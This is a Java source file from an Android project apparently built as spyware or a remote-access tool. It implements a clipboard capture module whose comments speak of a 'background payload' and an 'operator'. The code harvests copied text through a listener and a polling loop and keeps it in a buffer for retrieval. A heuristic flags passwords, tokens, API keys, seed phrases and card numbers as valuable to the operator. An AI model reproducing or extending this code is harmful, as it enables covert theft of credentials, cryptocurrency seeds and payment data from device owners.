package com.zaka.nexus.capture;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;

import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayDeque;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Clipboard capture.
 *
 * Two mechanisms, because neither is sufficient on its own:
 *
 *  - {@link ClipboardManager.OnPrimaryClipChangedListener} is instant and free,
 *    but from Android 10 it only fires while the app is in the foreground or is
 *    the default input method. A background payload therefore misses most
 *    copies.
 *
 *  - A slow poll catches the rest, but Android 10+ returns null for a
 *    background reader unless the app holds a role that grants clipboard
 *    access, so the poll is deliberately cheap and self-throttling rather than
 *    a tight loop.
 *
 * The result is honest: capture is complete when the payload is foregrounded
 * (screen mirroring, radar active, or the operator opened the console session
 * on-device) and best-effort otherwise. That is a platform limit, not a
 * limitation of this implementation, and the status surface reports it.
 */
public final class Clip {

    private static final int CAP = 200;

    /** Poll interval. Slow on purpose: a tight loop would burn battery for nothing. */
    private static final long POLL_MS = 1500;

    private static final ArrayDeque<JSONObject> RING = new ArrayDeque<>(CAP);

    private static final AtomicBoolean running = new AtomicBoolean(false);
    private static volatile HandlerThread thread;
    private static volatile Handler handler;
    private static volatile String lastHash = "";
    private static volatile long total;
    private static volatile boolean listenerRegistered;

    private Clip() {
    }

    /* ------------------------------------------------------------------ */
    /* lifecycle                                                           */
    /* ------------------------------------------------------------------ */

    public static void start(Context ctx) {
        if (ctx == null || !running.compareAndSet(false, true)) return;
        final Context app = ctx.getApplicationContext();

        try {
            thread = new HandlerThread("nexus-clip");
            thread.setDaemon(true);
            thread.start();
            handler = new Handler(thread.getLooper());

            // Instant path. Registered on the main looper: the framework
            // delivers on the thread that registered it.
            try {
                ClipboardManager cm =
                        (ClipboardManager) app.getSystemService(Context.CLIPBOARD_SERVICE);
                if (cm != null) {
                    cm.addPrimaryClipChangedListener(
                            () -> handler.post(Clip::grab));
                    listenerRegistered = true;
                }
            } catch (Throwable t) {
                U.w("clip", "listener: " + t.getMessage());
            }

            handler.post(new Runnable() {
                @Override
                public void run() {
                    if (!running.get()) return;
                    try {
                        grab();
                    } catch (Throwable t) {
                        U.w("clip", "poll: " + t.getMessage());
                    }
                    if (running.get()) handler.postDelayed(this, POLL_MS);
                }
            });

            U.d("clip", "started (listener=" + listenerRegistered + ")");
        } catch (Throwable t) {
            running.set(false);
            U.w("clip", "start: " + t.getMessage());
        }
    }

    public static void stop() {
        if (!running.compareAndSet(true, false)) return;
        try {
            if (handler != null) handler.removeCallbacksAndMessages(null);
            if (thread != null) thread.quitSafely();
        } catch (Throwable ignored) {
        }
        handler = null;
        thread = null;
        U.d("clip", "stopped");
    }

    public static boolean isRunning() {
        return running.get();
    }

    /* ------------------------------------------------------------------ */
    /* capture                                                             */
    /* ------------------------------------------------------------------ */

    private static void grab() {
        try {
            ClipboardManager cm =
                    (ClipboardManager) com.zaka.nexus.App.ctx()
                            .getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip()) return;

            ClipData clip = cm.getPrimaryClip();
            if (clip == null || clip.getItemCount() == 0) return;

            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < clip.getItemCount(); i++) {
                ClipData.Item item = clip.getItemAt(i);
                if (item == null) continue;
                CharSequence t = item.coerceToText(com.zaka.nexus.App.ctx());
                if (t != null) sb.append(t);
                if (i < clip.getItemCount() - 1) sb.append('\n');
            }

            String text = sb.toString();
            if (text.isEmpty()) return;

            // Dedupe: the poll and the listener both fire on the same copy.
            String hash = text.length() + ":" + text.hashCode();
            if (hash.equals(lastHash)) return;
            lastHash = hash;

            String label = "";
            try {
                if (clip.getDescription() != null
                        && clip.getDescription().getLabel() != null) {
                    label = clip.getDescription().getLabel().toString();
                }
            } catch (Throwable ignored) {
            }

            JSONObject o = new JSONObject();
            o.put("ts", System.currentTimeMillis());
            o.put("text", text);
            o.put("label", label);
            o.put("len", text.length());
            o.put("sensitive", looksLikeSecret(text));

            push(o);
            U.d("clip", "captured " + text.length() + " chars");
        } catch (Throwable t) {
            // Background clipboard reads throw or return null on 10+; that is
            // expected and not worth logging on every tick.
        }
    }

    /**
     * Flags the shapes that matter to an operator: keys, tokens, passwords,
     * card numbers. Cheap heuristic, deliberately noisy on the side of
     * flagging.
     */
    private static boolean looksLikeSecret(String s) {
        if (s.length() < 8 || s.length() > 512) return false;
        String low = s.toLowerCase();
        if (low.contains("password") || low.contains("passwd") || low.contains("token")
                || low.contains("secret") || low.contains("apikey") || low.contains("api_key")
                || low.contains("bearer ") || low.contains("private key")
                || low.contains("seed") || low.contains("mnemonic")) {
            return true;
        }
        // Long base64/hex blobs.
        if (s.length() >= 32 && s.matches("[A-Za-z0-9+/=_-]+")) return true;
        // Card-like digit runs.
        String digits = s.replaceAll("[\\s-]", "");
        return digits.matches("\\d{13,19}");
    }

    private static synchronized void push(JSONObject o) {
        RING.addFirst(o);
        while (RING.size() > CAP) RING.removeLast();
        total++;
    }

    /* ------------------------------------------------------------------ */
    /* read surface                                                        */
    /* ------------------------------------------------------------------ */

    public static synchronized JSONArray snapshot(int limit) {
        int n = Math.min(limit <= 0 ? 100 : limit, RING.size());
        JSONArray arr = new JSONArray();
        int i = 0;
        for (JSONObject o : RING) {
            if (i++ >= n) break;
            arr.put(o);
        }
        return arr;
    }

    public static synchronized int clear() {
        int n = RING.size();
        RING.clear();
        lastHash = "";
        return n;
    }

    public static long total() {
        return total;
    }

    public static JSONObject status() {
        JSONObject o = new JSONObject();
        try {
            o.put("running", running.get());
            o.put("listener", listenerRegistered);
            o.put("total", total);
            o.put("buffered", RING.size());
            o.put("note", listenerRegistered
                    ? "listener active; background reads are restricted from API 29"
                    : "poll only");
        } catch (Exception ignored) {
        }
        return o;
    }
}
